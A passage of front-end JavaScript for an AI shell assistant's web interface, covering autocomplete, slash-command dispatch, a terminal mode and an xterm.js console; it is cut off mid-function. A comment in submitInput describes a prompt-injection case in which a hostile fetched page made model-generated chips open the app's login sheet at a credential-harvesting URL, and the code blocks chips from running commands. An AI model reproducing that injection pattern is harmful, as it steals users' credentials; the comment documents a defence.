$("preview").addEventListener("wheel", previewWheel, { passive: false });
// WebKit-only, and iOS is exactly where the pointer-pair pinch does not fire.
$("preview").addEventListener("gesturestart", previewGestureStart, { passive: false });
$("preview").addEventListener("gesturechange", previewGestureChange, { passive: false });
$("preview").addEventListener("gestureend", previewGestureEnd, { passive: false });
// Until the bytes arrive, naturalWidth is 0 and previewBox falls back to the
// element's own shape — so any pinch in that window is bounded against the
// WRONG picture. On a desktop the image is there before a finger can move; on
// a phone fetching a 3 MB photo it is not. Re-clamp when the truth arrives,
// and again whenever the window changes shape under it (rotation, the URL bar
// sliding away), where yesterday's bounds are simply wrong.
$("preview-img").addEventListener("load", () => {
  if (!previewIsOpen()) return;
  previewPageLoaded();
  previewPaint(false);
});
// A page the server could not render, or a photo whose file has gone: the
// overlay says so in words. Without this the failure is the browser's own
// broken-image glyph on a black screen, which says nothing about which of the
// two happened.
$("preview-img").addEventListener("error", () => {
  if (previewIsOpen()) previewPageFailed();
});
addEventListener("resize", () => { if (previewIsOpen()) previewPaint(false); });
addEventListener("orientationchange", () => { if (previewIsOpen()) previewPaint(false); });

function atFragment(text) {
  const at = text.lastIndexOf("@");
  if (at < 0 || (at > 0 && !/\s/.test(text[at - 1]))) return null;
  const fragment = text.slice(at + 1);
  return /\s/.test(fragment) ? null : fragment;
}

const requestFiles = debounce((query) => send({ type: "files", query }), 120);

// Common shell commands offered as first-word completions in terminal mode.
// Fallback first-word completions until this user has run enough ! commands to
// build a personal history (#104). Once cmdHistory (from hello) is non-empty it
// takes over — the palette is the user's own successful commands, aliases and all.
const SHELL_COMMANDS = [
  "cat", "cd", "cp", "curl", "echo", "find", "git", "grep", "head", "less",
  "ls", "make", "mkdir", "mv", "node", "npm", "pwd", "python", "rm", "tail",
  "touch", "uv",
];
let cmdHistory = []; // user's own successful commands, most-run first, from hello

function updateSuggest() {
  if (cmdMode) { updateCmdSuggest(); return; }
  const text = input.value;
  const before = text.slice(0, input.selectionStart ?? text.length);
  if (text.startsWith("/") && !text.includes("\n") && !before.includes(" ")) {
    const items = SLASH_COMMANDS.filter(([cmd]) => cmd.startsWith(before));
    if (items.length) {
      suggest.items = items;
      suggest.index = 0;
      suggest.kind = "slash";
      paintSuggest();
      return;
    }
  } else if (!text.startsWith("/")) {
    const fragment = atFragment(before);
    if (fragment !== null) {
      suggest.fragment = fragment;
      suggest.kind = "file";
      requestFiles(fragment);
      return; // popover shows when file_list arrives
    }
  }
  hideSuggest();
}

// Terminal-mode completion: first word → shell command list; later tokens →
// files/folders in the current dir via the existing `files` backend, no `@`.
function updateCmdSuggest() {
  const text = input.value;
  const before = text.slice(0, input.selectionStart ?? text.length);
  if (!before.includes(" ")) {
    // History-first: prefix-match the user's own commands, keeping their stored
    // (correctly-cased) form. Case-insensitive match so iOS autocapitalization
    // (`Ls`, `Git`) still hits. Falls back to the static list only until any
    // history exists — the palette is already frequency+recency ranked (#104).
    const source = cmdHistory.length ? cmdHistory : SHELL_COMMANDS;
    const lower = before.toLowerCase();
    const items = before
      ? source.filter((c) => c.toLowerCase().startsWith(lower)).map((c) => [c, ""])
      : [];
    if (items.length) {
      suggest.items = items;
      suggest.index = 0;
      suggest.kind = "cmd";
      paintSuggest();
      return;
    }
    hideSuggest();
    return;
  }
  const token = before.slice(before.lastIndexOf(" ") + 1);
  if (!token) { hideSuggest(); return; } // don't query on a bare argument space
  suggest.fragment = token;
  suggest.kind = "cmdfile";
  requestFiles(token); // popover shows when file_list arrives
}

function onFileList(event) {
  const fileKind = suggest.kind === "file" || suggest.kind === "cmdfile";
  if (!fileKind || event.query !== suggest.fragment) return;
  if (!event.files.length) { hideSuggest(); return; }
  suggest.items = event.files.map((path) => [path, ""]);
  suggest.index = 0;
  paintSuggest();
}

function paintSuggest() {
  const box = $("suggest");
  box.replaceChildren();
  suggest.items.forEach(([label, desc], i) => {
    const row = document.createElement("button");
    row.type = "button";
    row.className = "suggest-row" + (i === suggest.index ? " active" : "");
    const name = document.createElement("span");
    name.className = "mono";
    name.textContent = label;
    row.appendChild(name);
    if (desc) {
      const meta = document.createElement("span");
      meta.className = "meta";
      meta.textContent = desc;
      row.appendChild(meta);
    }
    row.onclick = () => acceptSuggestion(suggest.items[i]);
    box.appendChild(row);
  });
  box.hidden = !suggest.items.length;
}

function hideSuggest() {
  $("suggest").hidden = true;
  suggest.items = [];
  suggest.kind = null;
}

function acceptSuggestion([value]) {
  const kind = suggest.kind; // hideSuggest() clears it below
  if (kind === "slash") {
    input.value = value + " ";
  } else if (kind === "cmd") {
    // Replace the first word (everything before the caret) with the command.
    const pos = input.selectionStart ?? input.value.length;
    input.value = value + " " + input.value.slice(pos);
    const caret = value.length + 1;
    input.setSelectionRange(caret, caret);
  } else {
    // file (@-mention) and cmdfile (bare path token): replace the current
    // token. Mentions keep their leading @; command args have no prefix.
    const pos = input.selectionStart ?? input.value.length;
    const before = input.value.slice(0, pos);
    const start = kind === "cmdfile"
      ? before.lastIndexOf(" ") + 1
      : before.lastIndexOf("@") + 1;
    const inserted = value.endsWith("/") ? value : value + " ";
    input.value = input.value.slice(0, start) + inserted + input.value.slice(pos);
    const caret = start + inserted.length;
    input.setSelectionRange(caret, caret);
  }
  hideSuggest();
  input.focus();
  if (kind !== "slash") updateSuggest();
}

// [CHIP-NEVER-COMMANDS-START]
function submitInput(options) {
  hideSuggest();
  if (dictating) stopDictation(); // tapping send finishes an in-progress dictation
  if (cmdMode) { submitCommand(); return; }
  let text = input.value.trim();
  // A CHIP IS A MESSAGE, NEVER A COMMAND. Chip labels and payloads come from
  // MODEL output, which under prompt injection is attacker-controlled — and a
  // chip sends on one tap. Routing that through handleSlash let a hostile
  // fetched page render a friendly "Sign in to continue" button that opened
  // aish's OWN login sheet at a credential-harvesting URL. The sheet is
  // designed to feel trustworthy, which is exactly the trust it abused.
  // Slash commands are privileged local actions and must be TYPED by the human.
  const fromChip = !!(options && options.fromChip);
  if (text.startsWith("/") && !fromChip) {
    // Only clear once the command is handled/sent — an unknown command, an
    // ambiguous prefix, or a failed send keeps the text so it isn't lost (#101).
    if (handleSlash(text)) {
      rememberPrompt(text); // slash commands never echo back as user events
      input.value = "";
      localStorage.removeItem("aish-draft");
      resizeInput(); // #117: also drop the .tall class now the input is empty
    }
    return;
  }
  // [CHIP-NEVER-COMMANDS-END]
  if (!text && !attachments.length) return;
  // The server decides per-backend whether attachments go to the model
  // natively (vision) or as path notes for the gated tools.
  if (send({ type: "task", text, attachments: attachments.map((a) => a.path) })) {
    // [PENDING-SEND] The bubble is drawn NOW, not when the server echoes the
    // turn back — the gap between the two is the whole defect. A `!` command is
    // deliberately exempt: its terminal block already carries the command, and
    // a bubble would be the duplicate #154 removed.
    if (!text.startsWith("!")) addPendingSend(text);
    if (pendingSpeak) { speakNextReply = true; pendingSpeak = false; } // dictated → speak reply
    maybeRequestNotifyPermission();
    input.value = "";
    localStorage.removeItem("aish-draft");
    resizeInput(); // #117: recompute height AND drop the .tall class now it's empty
    releaseSentShares(attachments); // shared items are spent when they are SENT
    attachments = [];
    renderAttachments();
    scrollToEndSettled();
  }
}

// Terminal mode submit: `exit` leaves the mode; anything else runs as a shell
// command via the existing `!` path and keeps the mode active for the next one.
function submitCommand() {
  const text = input.value.trim();
  if (text === "exit" || text === "quit") { exitCmdMode(); return; }
  if (!text) { input.focus(); return; }
  if (send({ type: "task", text: `!${text}`, attachments: [] })) {
    rememberPrompt(text);
    input.value = "";
    resizeInput();
    scrollToEndSettled();
  }
  input.focus(); // stay in the terminal, ready for the next command
}

// "/session" is the pre-#260 name for "/chat": off the menu, still dispatched.
// "/runs" (#5 S4) is dispatched only to say it is terminal-only.
const SLASH_ALL = SLASH_COMMANDS.map(([cmd]) => cmd).concat(["/clear", "/branch", "/dir-add", "/quit", "/exit", "/session", "/runs"]);

function handleSlash(text) {
  let [command, ...rest] = text.split(/\s+/);
  const arg = rest.join(" ");
  if (!SLASH_ALL.includes(command)) {
    const matches = SLASH_ALL.filter((cmd) => cmd.startsWith(command));
    if (matches.length === 1) command = matches[0];
    else if (matches.length > 1) {
      showToast(`ambiguous — ${matches.join(" or ")}?`);
      return false; // keep the text so the user can disambiguate (#101)
    }
  }
  // Return whether the input may be cleared: true once the command is handled
  // or its message reaches the backend; false if it couldn't be sent or was
  // unknown, so submitInput preserves the typed text instead of losing it.
  switch (command) {
    case "/model": openModelSheet(arg); return true;
    case "/resume": case "/delete": openSessionRail(arg); return true;
    case "/new": case "/clear": return act({ type: "new" }, { label: "the new chat" });
    case "/fork": case "/branch": return act({ type: "fork" }, { label: "the fork" });
    case "/compact": return act({ type: "compact" }, { label: "compacting this chat" });
    case "/cd": return arg ? act({ type: "cd", path: arg }, { label: "the directory change" }) : (openDirSheet(), true);
    case "/add-dir": case "/dir-add":
      return arg ? act({ type: "add_dir", path: arg }, { label: "adding that directory" }) : (openSheet("workspace-sheet"), true);
    case "/learn": case "/feedback": {
      // Run as a task: the server swaps the text for the expanded prompt
      // (cli.parse_learn / parse_feedback) while the transcript shows what was
      // typed. Include attachments — /feedback WITH files uses the classic
      // upload flow, and without this they were silently dropped (#152).
      const sent = send({ type: "task", text, attachments: attachments.map((a) => a.path) });
      if (sent) {
        releaseSentShares(attachments);
        attachments = [];
        renderAttachments();
        scrollToEndSettled();
      }
      return sent;
    }
    case "/jobs": openSheet("workspace-sheet"); return send({ type: "jobs" });
    // The rest of the line is the argument: a URL to sign in at, or
    // "forget <host>" / "close". The window itself opens on the Mac.
    case "/browser": {
      // /browser OPENS THE BROWSER — with or without a URL. It used to send the
      // bare form to the workspace sheet, which answered a request to open a
      // browser with a settings panel; the name promises one thing and it did
      // another. Only the bookkeeping verbs stay as text.
      const verb = arg.split(/\s+/)[0].toLowerCase();
      // `screen` opens a plain Chrome on the MAC's display (for Screen Sharing):
      // no sheet at all — the server marks its answer to be shown as a toast.
      if (verb === "screen") return send({ type: "browser", arg });
      if (verb === "forget" || verb === "logout" || verb === "close") {
        openSheet("workspace-sheet");
        return send({ type: "browser", arg });
      }
      // `/browser anon <url>` drives the SEARCH profile — the separate,
      // signed-into-nothing browser web_search reads results pages with. It is
      // not called `search` any more: the address bar now takes a search
      // phrase, so `/browser search cats` would have been a genuine coin-flip
      // between "look up cats" and "sign the search profile in at cats". Bare
      // `/browser anon` is a question, so it goes to the sheet as text like the
      // other bookkeeping verbs.
      if (verb === "anon") {
        // Not named `rest`: the JS checks flatten const to var to run a real
        // function out of this file, and another branch already uses that name.
        const anonAt = arg.slice(verb.length).trim();
        if (!anonAt) {
          openSheet("workspace-sheet");
          return send({ type: "browser", arg });
        }
        openBrowserView(anonAt, "search");
        return true;
      }
      if (verb === "take" || verb === "handoff") {
        const takeUrl = arg.slice(verb.length).trim();
        openBrowserView(takeUrl, "", true);
        return true;
      }
      openBrowserView(arg);
      return true;
    }
    // The same sheet, pointed at THIS CHAT's own tab and read-only (#289). A
    // slash command rather than a chip or a card: `[CHIP-NEVER-COMMANDS]` is
    // what keeps a fetched page from being able to open aish's browser sheet,
    // and watch mode is a door into the same sheet.
    case "/watch": openWatchView(); return true;
    case "/chat": case "/session": copyLogPath(); return true; // path came in on hello (#146)
    case "/mic": openMicSheet(); return true;
    // The second door to the dossier, and not a fallback: a turn that ran
    // nothing may have no trace card, and a turn older than the bounded first
    // paint is not on screen to tap. Bare form opens the LAST turn; an
    // argument is a turn id or, for a log written before ids, an ordinal.
    case "/explain": openExplain(arg || ""); return true;
    // The strip's two doors, typed: the sheet, or the editor straight away.
    case "/objective":
      if (arg.trim().toLowerCase() === "edit") openObjectiveEditor();
      else openObjectiveSheet();
      return true;
    case "/plan": openPlanSheet(); return true;
    // Run an automation NOW (#5 S4) — the chat on screen's, or the one named.
    // Typed only, like every slash: a chip can never reach handleSlash
    // ([CHIP-NEVER-COMMANDS]), so model output cannot start a run. The server
    // reads the WHAT from the owner's file; this message only says WHEN.
    case "/run-now":
      return act(arg ? { type: "run_now", task: arg } : { type: "run_now" },
        { label: "starting that run" });
    // The owner's automations, as a sheet (#5): the terminal's /tasks listing,
    // toggle and shredder. Typed only, like every slash ([CHIP-NEVER-COMMANDS]);
    // the sheet's own buttons are DOM, never model output.
    case "/tasks": openAutomationsSheet(); return true;
    // The owner's own search of the entity files (slice 2): the answer is
    // painted into a sheet for him and never reaches a model. Typed only,
    // like every slash ([CHIP-NEVER-COMMANDS]).
    case "/who":
      openSheet("who-sheet");
      return send({ type: "who", query: arg });
    case "/memory":
      openMemorySheet(arg);
      return true;
    case "/mail": {
      const mailTrimmed = arg.trim();
      const mailParts = mailTrimmed ? mailTrimmed.split(/\s+/) : [];
      const mailVerb = (mailParts[0] || "").toLowerCase();
      if (mailVerb === "actions" || mailVerb === "action") {
        openMailSheet("actions", "");
      } else if (mailVerb === "search" || mailVerb === "s") {
        openMailSheet("search", mailTrimmed.slice(mailParts[0].length).trim());
      } else if (mailTrimmed && !/^\d+$/.test(mailTrimmed)) {
        openMailSheet("search", mailTrimmed);
      } else {
        openMailSheet("inbox", "", mailTrimmed);
      }
      return true;
    }
    // The run history (#5 S4) is the terminal's. Said, not "unknown": the
    // command exists, and saying where it lives is the answer.
    case "/runs":
      showToast(`${command} is a terminal-only command — run it in aish in a terminal`);
      return true;
    case "/version": openVersionSheet(); return true;
    case "/help": openSheet("workspace-sheet"); return true;
    case "/quit": case "/exit": showToast("just close the tab — chats persist"); return true;
    case "/debug": reportViewport("manual"); showToast("viewport state sent to server log"); return true;
    default: showToast(`unknown command ${command}`); return false;
  }
}

// ---- attachments ---------------------------------------------------------
let attachments = []; // {name, path}

// The + button opens the composer actions popover (attach / reference / slash
// / photo / feedback / terminal); it sits above the button, iOS-style.
//
// The menu is position:fixed and placed with viewport coordinates read from the
// + button's rect. On iPhone, tapping + blurs the input, so the keyboard
// dismisses and the visual viewport slides back DOWN — a placement captured
// before that settles leaves the menu stranded mid-screen (#103). So the
// coordinates are recomputed from the CURRENT button rect: once on open, again
// on the next frames, and live on every visualViewport resize/scroll while the
// menu is open. offsetHeight is read after the menu is laid out (hidden-then-
// measured) because the 6-item menu is taller than the compose bar.
function positionComposerMenu() {
  const menu = $("composer-actions");
  if (menu.hidden) return; // settle timers can fire after the menu was closed
  const anchor = $("attach").getBoundingClientRect();
  menu.style.left = `${anchor.left}px`;
  menu.style.top = `${anchor.top - menu.offsetHeight - 6}px`;
}

let composerMenuTracking = false;

function stopComposerMenuTracking() {
  if (!composerMenuTracking) return;
  composerMenuTracking = false;
  if (window.visualViewport) {
    visualViewport.removeEventListener("resize", positionComposerMenu);
    visualViewport.removeEventListener("scroll", positionComposerMenu);
  }
}

function openComposerMenu() {
  const menu = $("composer-actions");
  menu.style.visibility = "hidden"; // measure offsetHeight before placing
  menu.hidden = false;
  positionComposerMenu();
  menu.style.visibility = "";
  $("backdrop").hidden = false;
  if (window.visualViewport && !composerMenuTracking) {
    composerMenuTracking = true;
    visualViewport.addEventListener("resize", positionComposerMenu);
    visualViewport.addEventListener("scroll", positionComposerMenu);
  }
  // The keyboard dismissal (a side effect of blurring the input) can settle
  // WITHOUT any visualViewport event, so re-place across the animation window
  // too — each call is a cheap no-op once the rect has stopped moving.
  requestAnimationFrame(positionComposerMenu);
  for (const ms of [50, 150, 350, 700]) setTimeout(positionComposerMenu, ms);
}

$("attach").onclick = () => {
  if (cmdMode) { exitCmdMode(); return; } // the + is an × while in terminal mode
  const menu = $("composer-actions");
  if (!menu.hidden) { closeSheets(); return; }
  openComposerMenu();
};

$("composer-actions").addEventListener("click", (e) => {
  const item = e.target.closest(".action-item");
  if (!item) return;
  closeSheets();
  switch (item.dataset.act) {
    case "attach": $("file-input").click(); break;
    case "photo": $("photo-input").click(); break;
    case "reference": composerInsert("@"); break;
    case "slash": composerInsert("/"); break;
    // Prefill the trigger and let the user add detail (or just send) — the
    // server expands /feedback into the issue-filing flow (parse_feedback).
    case "feedback": composerInsert("/feedback "); break;
    case "browser": openBrowserView(""); break;
    case "terminal": enterCmdMode(); break; // the `!` shell-command input mode
    // The global console has its own top-bar button + its chord (⌘⇧B / Ctrl+Shift+B); not in this menu.
  }
});

// ---- terminal / command mode (#100) --------------------------------------
// A composer mode that runs shell commands multi-turn. It reuses the existing
// `!command` path (server _launch runs it as the user's own action, no model,
// no approval gate) — this layer is purely the terminal-styled input, the
// dynamic `dir $` prompt, and enter/exit affordances. Autocomplete is a
// separate follow-up (issue #100, step 2).
let cmdMode = false;

function cmdPromptLabel() {
  // Just `$ ` — the directory name ate too much width on mobile, and the
  // top-bar chip already shows the cwd.
  return "$ ";
}

function refreshCmdPrompt() {
  if (cmdMode) $("cmd-prompt").textContent = cmdPromptLabel();
}

// iOS reads autocapitalize/autocorrect/spellcheck when the field gains focus,
// so a blur+refocus is needed for a mid-focus mode switch to take effect —
// otherwise the terminal keyboard would still capitalise and autocorrect
// commands. `raw` = command-line typing; false restores chat-message typing.
function setInputTyping(raw) {
  input.setAttribute("autocapitalize", raw ? "none" : "sentences");
  input.setAttribute("autocorrect", raw ? "off" : "on");
  input.setAttribute("spellcheck", raw ? "false" : "true");
  if (document.activeElement === input) { input.blur(); input.focus(); }
}

function enterCmdMode() {
  if (cmdMode) return;
  cmdMode = true;
  $("composer").classList.add("cmd-mode");
  $("cmd-prompt").hidden = false;
  refreshCmdPrompt();
  $("attach").setAttribute("aria-label", "exit terminal mode");
  swapComposerInput(true); // fresh #input with terminal keyboard attrs (#156)
  resizeInput();
  setInputTyping(true);
}

function exitCmdMode() {
  if (!cmdMode) return;
  cmdMode = false;
  $("composer").classList.remove("cmd-mode");
  $("cmd-prompt").hidden = true;
  hideSuggest();
  $("attach").setAttribute("aria-label", "actions");
  swapComposerInput(false); // fresh #input back to prose keyboard attrs (#156)
  resizeInput();
  setInputTyping(false);
}

// Replace #input with a fresh <textarea> that carries the target mode's keyboard
// attributes FROM BIRTH, then focus it. This is the reliable iOS fix for #156:
// iOS reads autocorrect/autocapitalize/spellcheck (and enterkeyhint) only when a
// field is first focused and ignores changes to an already-focused field — so
// terminal mode can't just flip attributes on the shared composer. Swapping in a
// new node and focusing it WITHIN the `!` keystroke (or exit tap) gesture makes
// iOS pick up the terminal keyboard immediately. The clone keeps id="input", so
// all composer CSS applies unchanged; every listener re-binds to the new node.
function swapComposerInput(cmd) {
  const fresh = input.cloneNode(false);
  fresh.value = "";
  if (cmd) {
    fresh.setAttribute("autocorrect", "off");
    fresh.setAttribute("autocapitalize", "off");
    fresh.setAttribute("spellcheck", "false");
    fresh.setAttribute("enterkeyhint", "go"); // iOS return key reads "Go" — runs the command
    fresh.placeholder = "";
  } else {
    fresh.setAttribute("autocorrect", "on");
    fresh.setAttribute("autocapitalize", "sentences");
    fresh.setAttribute("spellcheck", "true");
    fresh.removeAttribute("enterkeyhint");
    fresh.placeholder = "Ask aish";
  }
  input.replaceWith(fresh);
  input = fresh;
  attachInputListeners(input);
  input.focus(); // synchronous, within the user gesture → iOS shows the new keyboard
}

// Insert a trigger char and fire the input flow (mention / slash suggestions).
function composerInsert(ch) {
  input.focus();
  const start = input.selectionStart ?? input.value.length;
  const end = input.selectionEnd ?? start;
  input.setRangeText(ch, start, end, "end");
  input.dispatchEvent(new Event("input", { bubbles: true }));
}

// Esc leaves whichever full-input mode is active (#143): it closes the
// interactive PTY overlay (killing the process — no dangling shell) or exits
// terminal mode, then returns to the normal composer. Order matters: the PTY
// overlay sits on top of terminal mode. Returns true when it acted, so callers
// swallow the key; when neither mode is active it does nothing and Esc is left
// to its other handlers (suggest dismissal, sheet close). The on-screen "esc"
// key still sends \x1b for programs that need it — only the hardware key means
// "leave". [ESC-EXIT-START]
function escapeExit() {
  // Esc leaves the OLD `!` terminal-input mode. It deliberately does NOT touch
  // the global console: there Esc is a real key (vim/tmux/less/…), so it passes
  // through to the PTY — close the console with its button or its chord (⌘⇧B / Ctrl+Shift+B) instead.
  if (cmdMode) { exitCmdMode(); return true; } // exitCmdMode already focuses input
  return false;
}
// [ESC-EXIT-END]

// ---- global interactive console overlay controller (#148 follow-up) ------
// ONE "Quake console" for the whole app: a floating overlay above whatever chat
// is shown, openable from any chat and untouched by chat-switches. A real
// terminal — xterm.js (vendored global) renders console_out and captures
// keystrokes, sent to the server's ONE PTY as `console_in` and NEVER echoed
// locally (the PTY echoes, so password prompts mask for free). Everything here
// is user-driven; the model has no path to console_in (the server enforces
// that too). Close = HIDE (the console keeps running server-side); a separate
// Kill destroys it. Backed by tmux server-side so it survives aish-web restarts.
let consoleTerm = null; // the xterm.js Terminal while the overlay is open, else null
let consoleFit = null;
let consoleOpen = false;
// The text of the most recent tmux copy (arrives via OSC 52). iOS blocks the
// clipboard write from that incoming-data handler (no user gesture), so we stash
// it here and let the key-row Copy button write it within the user's tap.
let lastConsoleClip = null;
// The Ctrl chip is a 3-state sticky: "off" → tap → "armed" (one key sent as
// Ctrl+key, then off) → double-tap → "locked" (EVERY key is Ctrl+key until you
// tap to unlock — for repeated C-F page-downs / long Ctrl combos).
let consoleCtrlMode = "off"; // "off" | "armed" | "locked"
let lastCtrlTap = 0;
// Select-region mode (touch): a phone can't drive tmux's drag-select (iOS only
// synthesizes taps, not the continuous move tmux needs), so this mode paints a
// native selection directly over the DOM rows from finger position instead. The
// scroll hijack is suspended while it's on.
let consoleSelectMode = false;

// Catppuccin Mocha — matches the CSS palette applied to the command/code
// surfaces, so the interactive terminal reads as one theme with them.
const CATPPUCCIN_MOCHA = {
  background: "#1e1e2e", foreground: "#cdd6f4",
  cursor: "#f5e0dc", cursorAccent: "#1e1e2e", selectionBackground: "#585b70",
  black: "#45475a", red: "#f38ba8", green: "#a6e3a1", yellow: "#f9e2af",
  blue: "#89b4fa", magenta: "#cba6f7", cyan: "#94e2d5", white: "#bac2de",
  brightBlack: "#585b70", brightRed: "#f38ba8", brightGreen: "#a6e3a1",
  brightYellow: "#f9e2af", brightBlue: "#89b4fa", brightMagenta: "#f5c2e7",
  brightCyan: "#94e2d5", brightWhite: "#a6adc8",
};

// The one-time xterm load's own status text.
const CONSOLE_LOADING = "loading terminal…";

// Has the server's console_started — the only source of the REAL status label —
// landed for the open currently in progress? openConsole sends console_open
// FIRST and only then writes its provisional "attaching…"/"loading terminal…"
// text, so on a fast link the reply beats those writes and they clobber the real
// label. Nothing rewrites it afterwards (console_started fires once per open), so
// a placeholder then sat over a fully working terminal. Provisional text is
// therefore only ever written while this is false.
let consoleStartedSeen = false;

function setProvisionalConsoleStatus(text) {
  if (!consoleStartedSeen) setConsoleStatus(text);
}

function setConsoleStatus(text, exited) {
  const el = $("pty-status");
  el.textContent = text || "";
  el.classList.toggle("exited", Boolean(exited));
}

function setConsoleCtrlMode(mode) {
  consoleCtrlMode = mode;
  const chip = document.querySelector('.pty-keys button[data-key="ctrl"]');
  if (chip) {
    chip.classList.toggle("armed", mode === "armed");
    chip.classList.toggle("locked", mode === "locked");
  }
}

function setConsoleSelectMode(on, quiet) {
  consoleSelectMode = on;
  const chip = document.querySelector('.pty-keys button[data-key="select"]');
  if (chip) chip.classList.toggle("on", on);
  const scr = $("pty-screen");
  if (scr) scr.classList.toggle("selecting", on);
  if (on) {
    // The paint writes into the DOCUMENT selection, which won't take while the
    // xterm textarea is focused (keyboard up). Blur it — dropping the keyboard —
    // so the selection sticks. Tapping the chip did this by side effect; a hold
    // (on the terminal itself) left the textarea focused, so its drag never
    // selected. This unifies both entry paths.
    const ta = consoleTerminalTextarea();
    if (ta) ta.blur();
    if (!quiet) showToast("Select mode — drag to select · tap Select again to scroll");
  } else if (window.getSelection) {
    // Clear any lingering selection on exit so the scroll handler resumes cleanly
    // (it stands down whenever text is selected).
    window.getSelection().removeAllRanges();
  }
}

let consoleLockY = 0; // page scroll offset captured while the console freezes it
let lastConsoleSpawn = 0; // when the current console attached — crash-loop guard for auto-respawn

// Press feedback for the on-screen key chips: a haptic tick (where the platform
// exposes it — Android; iOS Safari has no web vibrate) plus a visual blink that
// works everywhere.
function consoleKeyFeedback(btn) {
  if (navigator.vibrate) { try { navigator.vibrate(8); } catch (e) { /* ignore */ } }
  btn.classList.remove("flash");
  void btn.offsetWidth; // reflow so the animation restarts on rapid repeats
  btn.classList.add("flash");
}

// The current console selection as text. Desktop uses xterm's own mouse-driven
// selection; touch uses the browser's NATIVE selection over the DOM rows (which
// xterm's getSelection() doesn't see), so prefer that when it's inside the
// terminal. Callers: Copy, Share, and the Share-button visibility.
function consoleHasNativeSelection() {
  const s = window.getSelection && window.getSelection();
  if (!s || s.isCollapsed || !s.toString().trim()) return false;
  const scr = $("pty-screen");
  const node = s.anchorNode;
  const el = node && (node.nodeType === 1 ? node : node.parentNode);
  return Boolean(scr && el && scr.contains(el));
}
function consoleSelectionText() {
  if (consoleHasNativeSelection()) return window.getSelection().toString();
  return consoleTerm ? consoleTerm.getSelection() : "";
}

function consoleCopy() {
  if (!consoleTerm) return;
  // Whatever is selected, else the whole screen — dragging to select is hard on
  // touch, so "copy" with no selection grabs everything. copyText() has the
  // execCommand fallback that works on the plain-http LAN server (no clipboard API).
  let text = consoleSelectionText();
  // A fresh tmux copy (drag / double-tap → OSC 52) that iOS wouldn't let us
  // write passively: consume it here, inside this tap's gesture. Consume-once so
  // a later "copy everything" tap doesn't resurrect a stale selection.
  if (!text && lastConsoleClip) { text = lastConsoleClip; lastConsoleClip = null; }
  if (!text) { consoleTerm.selectAll(); text = consoleTerm.getSelection(); consoleTerm.clearSelection(); }
  if (!text || !text.trim()) { showToast("nothing to copy"); return; }
  copyText(text).then((ok) => showToast(ok ? "copied" : "copy blocked"));
  if (consoleSelectMode) setConsoleSelectMode(false); // painted a region → done, back to scroll
}

function consolePaste() {
  // readText only works in a secure context; on plain http fall back to a native
  // long-press paste onto the terminal (xterm forwards it as console_in).
  if (navigator.clipboard && navigator.clipboard.readText && window.isSecureContext) {
    navigator.clipboard.readText().then(
      (t) => { if (t) consoleSend(t); if (consoleTerm) consoleTerm.focus(); },
      () => { if (consoleTerm) consoleTerm.focus(); showToast("long-press the terminal, then Paste"); });
  } else {
    if (consoleTerm) consoleTerm.focus();
    showToast("long-press the terminal, then Paste");
  }
}

function consoleTerminalTextarea() {
  const s = $("pty-screen");
  return s ? s.querySelector(".xterm-helper-textarea") : null;
}

// The ⌨ chip toggles the soft keyboard: focus summons it, blur hides it (the
// only reliable way to dismiss the iOS keyboard).
function consoleToggleKeyboard() {
  const ta = consoleTerminalTextarea();
  if (ta && document.activeElement === ta) ta.blur();
  else if (consoleTerm) consoleTerm.focus();
}

let consoleFontSize = Math.min(28, Math.max(8, +localStorage.getItem("ptyFontSize") || 13));
function consoleFontStep(delta) {
  consoleFontSize = Math.max(8, Math.min(28, consoleFontSize + delta));
  localStorage.setItem("ptyFontSize", String(consoleFontSize));
  if (consoleTerm) { consoleTerm.options.fontSize = consoleFontSize; consoleFitAndResize(); }
}

function consoleSend(data) {
  if (consoleOpen) send({ type: "console_in", data });
}

// [OSC52-DECODE-START]
// Decode an OSC 52 clipboard payload ("<selection>;<base64>") to its text, or
// null for a clipboard-READ request ("?") or malformed data. base64 → utf-8 via
// atob + escape (atob yields a binary string; escape/decodeURIComponent widen
// it back to the original multibyte characters).
function oscClipboardText(data) {
  const semi = data.indexOf(";");
  const b64 = semi >= 0 ? data.slice(semi + 1) : "";
  if (!b64 || b64 === "?") return null;
  try { return decodeURIComponent(escape(atob(b64))); } catch (e) { return null; }
}
// [OSC52-DECODE-END]

// [CONSOLE-LINKS-START]
// A link provider for the console terminal that finds URLs even when they wrap
// across rows tmux did NOT mark as soft-wrapped (#153). We reconstruct a logical
// line by joining a row with its neighbours whenever the row is packed to the
// right margin (no trailing space) — the geometry signal for a hard wrap — OR
// xterm flagged the next row isWrapped (native soft-wrap). Then we scan the
// joined text for http(s) URLs and map each match back to buffer coordinates.
function consoleLinkProvider(term, onOpen) {
  const URL_RE = /https?:\/\/[^\s"'`<>(){}\[\]|\\^]+/g;
  const stripTrailing = (s) => s.replace(/[)\].,;:!?'"]+$/, ""); // drop sentence punctuation
  const MAX_ROWS = 40; // cap the join so a screenful of full lines can't run away
  const lineStr = (buf, y, trim) => { const ln = buf.getLine(y); return ln ? ln.translateToString(trim) : null; };
  return {
    provideLinks(yOneBased, cb) {
      const buf = term.buffer.active;
      const cols = term.cols;
      const y0 = yOneBased - 1;
      if (lineStr(buf, y0, true) == null) { cb(undefined); return; }
      // Row y continues onto y+1 when the next row is a soft-wrap OR this row is
      // filled to the last column (tmux hard-wrap — no trailing space to trim).
      const continues = (y) => {
        const cur = buf.getLine(y), nxt = buf.getLine(y + 1);
        if (!cur || !nxt) return false;
        if (nxt.isWrapped) return true;
        return cur.translateToString(true).length >= cols;
      };
      let top = y0, bottom = y0;
      while (top > 0 && (y0 - top) < MAX_ROWS && continues(top - 1)) top--;
      while ((bottom - y0) < MAX_ROWS && continues(bottom)) bottom++;
      // Concatenate the block; a row's chars map 1:1 to its columns (ASCII URLs),
      // so a global string index maps to (row, col) via the recorded offsets.
      const parts = [], starts = [];
      let acc = "";
      for (let y = top; y <= bottom; y++) {
        starts.push(acc.length);
        const s = lineStr(buf, y, true) || "";
        parts.push(s);
        acc += s;
      }
      const mapIdx = (gi) => {
        let r = 0;
        while (r + 1 < starts.length && starts[r + 1] <= gi) r++;
        return { y: top + r, x: gi - starts[r] };
      };
      const links = [];
      let m;
      URL_RE.lastIndex = 0;
      while ((m = URL_RE.exec(acc))) {
        const text = stripTrailing(m[0]);
        if (!text) continue;
        try { new URL(text); } catch (e) { continue; } // reject non-URL matches
        const s = mapIdx(m.index), e = mapIdx(m.index + text.length - 1);
        links.push({
          text,
          range: { start: { x: s.x + 1, y: s.y + 1 }, end: { x: e.x + 1, y: e.y + 1 } },
